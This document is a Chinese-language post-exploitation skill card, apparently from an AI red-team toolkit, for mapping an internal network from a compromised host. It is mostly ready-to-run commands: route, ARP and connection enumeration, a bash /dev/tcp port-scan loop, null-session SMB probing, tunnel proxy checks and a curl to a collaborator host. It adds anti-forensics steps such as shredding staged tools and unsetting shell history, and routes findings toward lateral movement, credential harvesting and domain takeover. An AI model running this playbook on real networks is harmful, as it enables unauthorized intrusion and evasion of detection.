---
name: host-topology-recon
aliases: ["这跳板后面还能到哪", "画一下内网网段", "arp表里一堆邻居", "路由表好几条怎么走"]
description: >-
  有主机权限要画内网。触发：`ip route` 出来好几条、`arp -a` 有一堆邻居、
  `ss -tnp` 里有指向 10./172.16./192.168. 的 ESTAB、resolv.conf 指向内网 DNS、
  或者你不知道这台跳板后面还能到哪。产出：网段清单 + 下一跳 + 每个段的「已实测可达端口」。
group: postexp
chain_stage: ⑪ 拿权后
absorbed:
  - internal-recon（五个 Phase：位置分析 → 存活 → 端口 → 关键设施 → 地图）
  - 双网卡 / 路由表 / ARP / 已连接对端四源交叉
  - netspy-recon 的相邻网段推测口径
version: 1.0.0
---

# 主机侧内网拓扑

## 一、触发信号

- `ip -4 route` / `route print -4` 出现 ≥2 条 `default`，或出现 `10.` `172.16-31.` `192.168.` 的具体网段
- `ip neigh` / `arp -a` 有 ≥3 条非 incomplete 的邻居，MAC 段不统一（说明跨了设备）
- `ss -tnp state established` 里有对内网地址的长连接（数据库 3306/1432、LDAP 389、SMB 445、Redis 6379）
- `/etc/resolv.conf` 的 `nameserver` 是内网地址；`/etc/hosts` 里有一批内网主机名
- Windows：`ipconfig /all` 出现多个「以太网适配器」（双网卡跳板）、`nltest /dsgetdc:<DOMAIN>` 能返回 DC
- 你手上只有一台机器的 shell，但任务要求「内网资产权限」
- 返回码参考：`ip route get <IP>` 报 `unreachable` / `Network is unreachable`

## 二、判据

| 级别 | 判定条件（门槛写死） | 记什么 |
|---|---|---|
| `confirmed`（可达） | 从**当前立足点**发起 TCP 握手成功 **且** 拿到应用层证据：`curl` 返回 HTTP 状态行 / `nc` 读到 banner / `nxc` 拿到 `STATUS_*`。三条里任一条即可，只有握手没有应用层证据也够 | 网段 + 目标 + 端口 + 应用层回显 |
| `confirmed`（网段存在） | 路由表有该段 **且** ARP/邻居表里有该段内 ≥1 个真实 MAC（非 `00:00:00:00:00:00`、非 `incomplete`） | 网段 + 下一跳 + 邻居证据 |
| `unverified` | 只有路由条目（路由表有这一段，对端证据为零）；或只有 ICMP echo（`ping` 通）而没测端口 | 只进台账 |
| `hint` | `ss` 里有指向内网的长连接但目标已断（`TIME_WAIT`/`CLOSE_WAIT`）；DNS 后缀指向某个内网域 | 记线索来源（连接表行号/DNS 记录） |
| `false-positive` | 路由表有网段但 `ip route get` 报 `unreachable`（黑洞路由）；ARP 条目是 `incomplete` 或全零 MAC；`curl` 通的是本机/上游反代（比对 `Server` 头与本机 `nginx -v`）；`ping` 通是网关代答（ICMP proxy / anycast） | 记排除原因 |

硬门槛：**「可达」= 上一跳明确 + 目标端口握手成功 + 应用层回显**。只有 `ping` 通一律记 `unverified`。

## 三、命令

### 3.1 Linux：四源交叉（路由 / 邻居 / 连接 / DNS）

```bash
# 路由：默认只看 main 表会漏策略路由，必须 table all
ip -4 route show; ip -4 route show table all; ip rule show
ip -4 route get <TARGET>                      # 判断某 IP 走哪张表、哪条路
cat /proc/net/route                          # 兜底（ip 命令被删时）

# 邻居：真实 MAC 才算对端存在
ip neigh show; arp -an 2>/dev/null; cat /proc/net/arp

# 已连接对端：这是最值钱的一源——业务自己告诉你的内网地址
ss -tnp state established
ss -lntup
conntrack -L 2>/dev/null | head -50           # 有 conntrack 时能看全 NAT 后的对端
cat /proc/net/tcp | awk 'NR>1{print $3}' | cut -d: -f1 | sort -u | head

# DNS / hosts / 域信息
cat /etc/resolv.conf; cat /etc/hosts; cat /etc/nsswitch.conf | grep hosts
dnsdomainname 2>/dev/null; realm list 2>/dev/null

# 双网卡跳板判定
ip -o link show | grep -v lo; ip -4 addr show | grep -E 'inet |^[0-9]+:'
```

### 3.2 Windows：等效四源

```powershell
ipconfig /all
route print -4
arp -a
Get-NetIPAddress -AddressFamily IPv4 | Format-Table IPAddress,PrefixLength,InterfaceAlias -Auto
Get-NetRoute -AddressFamily IPv4 | Format-Table DestinationPrefix,NextHop,RouteMetric,InterfaceAlias -Auto
Get-NetNeighbor -AddressFamily IPv4 | Format-Table IPAddress,LinkLayerAddress,State -Auto
Get-NetTCPConnection -State Established | Sort-Object RemoteAddress |
  Format-Table LocalAddress,LocalPort,RemoteAddress,RemotePort,OwningProcess -Auto
Get-DnsClientServerAddress -AddressFamily IPv4
nltest /dsgetdc:<DOMAIN> 2>$null
net view \\<TARGET> 2>$null
```

### 3.3 从网段到可达清单（有路由不代表通，必须每个端口实测）

```bash
# 批量 TCP 探活（不用装工具，bash 内建 /dev/tcp）
for ip in 10.1.2.1 10.1.2.5 10.1.2.10; do
  for p in 22 80 443 445 1433 3306 3389 5985 6379 8080; do
    timeout 2 bash -c "echo > /dev/tcp/$ip/$p" 2>/dev/null && echo "OPEN $ip:$p"
  done
done

# 应用层证据（这一步才把 unverified 升成 confirmed）
curl -m 3 -sS -I "http://<TARGET>:8080/" | head -3
printf '\n' | timeout 3 nc -w2 <TARGET> 22 | head -2          # SSH banner: SSH-2.0-OpenSSH_*
nxc smb <TARGET> -u '' -p '' 2>&1 | tail -3

# 只看某一跳通不通（不测端口）
ip route get <TARGET>; traceroute -n -m 4 -w 1 <TARGET> 2>/dev/null || tracepath -n <TARGET>
```

### 3.4 经隧道验证（隧道建好之后所有验证都必须带代理）

```bash
curl -m 5 -sS -I --socks5-hostname 127.0.0.1:1080 "http://<TARGET>:8080/" | head -3
proxychains4 -q -f /etc/proxychains4.conf curl -m 5 -sS -I "http://<TARGET>/" | head -3
nxc smb <TARGET> -u '' -p '' --proxy socks5://127.0.0.1:1080
```

### 3.5 出网与跨段方向（决定隧道选型）

```bash
# 从这台机器往外，能到哪一段
for net in 10.0.0.0 10.1.0.0 172.16.0.0 192.168.1.0; do
  gw=$(ip -4 route show | awk -v n="$net" '$1==n"/16"||$1==n"/24"{print $3}')
  echo "$net gw=${gw:-none}"
done
# 判断是不是 NAT 后面（源地址会被改）
curl -m 5 -sS http://<COLLAB>/ip
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 一份网段 + 下一跳清单 | 建隧道把流量带出来 | `tunnel-c2` |
| 隧道可用 | 四段推进（收集→梳理→发现→利用） | `internal-pivot-scan` |
| 段内有 445/5985/22 且有凭据 | 直接横向 | `lateral-movement` |
| 段内发现 88+389+445 同机 | 域控定位 | `ad-domain-dominance` |
| 段内发现 3306/1432/6379 直连 | 数据库面 | `db-privesc` |
| 双网卡主机（两段可见） | 拿它当二级跳板 | `tunnel-c2` 的多级段 |
| DNS 指向内网域 | 域名资产与域用户枚举 | `asset-family-expansion` → `ad-domain-dominance` |
| 只有一台主机、其余全不可达 | 回来继续挖本机凭据 | `host-credential-harvest` |
| 边界设备（VPN/防火墙管理口） | 设备面 | `network-security-device` |

## 五、常见假阴性

1. **ARP/邻居表是缓存不是现状**：`ip neigh` 里 `STALE`/`DELAY` 的对端早已下线时条目照样在，误判「网段活」；反之容器内邻居表为空也不代表段里没人。
2. **容器里 `/proc/net/route` 只有一条默认路由**：看不到宿主机网段。要回到宿主 namespace（`nsenter -t 1 -n` 或从宿主机侧看）才有完整拓扑。
3. **只 ping 不通就否掉整个段**：大量内网禁 ICMP 但 445/3389 通。必须 TCP 测，别用 `ping` 当存活判据。
4. **单表看不全**：策略路由（`ip rule`）把不同源地址导到不同表，只跑 `ip route` 会漏整段路由；必须 `ip route show table all`。
5. **`net view` 失败**（浏览服务/Computer Browser 关闭）≠ 网络不通，Windows 域内这是常态。
6. **隧道建了但 curl 没带代理**：`curl http://10.x/` 实际打的是攻击侧本机服务，得到 200 就记「可达」——假可达，必须 `--socks5-hostname` 或 `proxychains`。
7. **只看一台跳板**：分段网络里跳板只看见自己那一段，`ss` 里的长连接才是别的段的线索，别漏了连接表这一源。

## 六、清理与留痕

- ARP/邻居探测会在**目标网关的 ARP 表**留条目，本机侧清不掉；把它算作噪声预算，控制探测速率（每段 <10 包/秒，`/24` 扫完不超过 30 秒）。
- 端口探测会在目标防火墙/IDS 留记录；不做全端口，先按 §3.1 的连接表挑「业务自己在用的端口」，噪声最低。
- 不落地工具：所有探测用 bash 内建 `/dev/tcp`、`curl`、`nc`；要上 `nmap`/`fscan` 就把二进制放 `/dev/shm` 并 `shred -u` 清，Windows 放 `C:\Users\Public` 后 `del /f /q`。
- 命令历史：`unset HISTFILE` 或命令前加空格（`HISTCONTROL=ignorespace` 环境）。
- 隧道用完在台账标 `down`（`redteam_tunnel_update status=down`），别让后来的角色误用一个已死的监听。
- 拓扑结论落 `redteam_asset_add`（`provenance=active` + `tool`），每个网段一条，别只写在自己脑子里。

## 七、与相邻卡分工

本卡只产「网段 + 下一跳 + 已实测可达端口」这张地图；端口指纹与版本识别归 `port-service-fingerprint`，进段后的系统化扫描归 `internal-pivot-scan`，把流量带出来归 `tunnel-c2`。
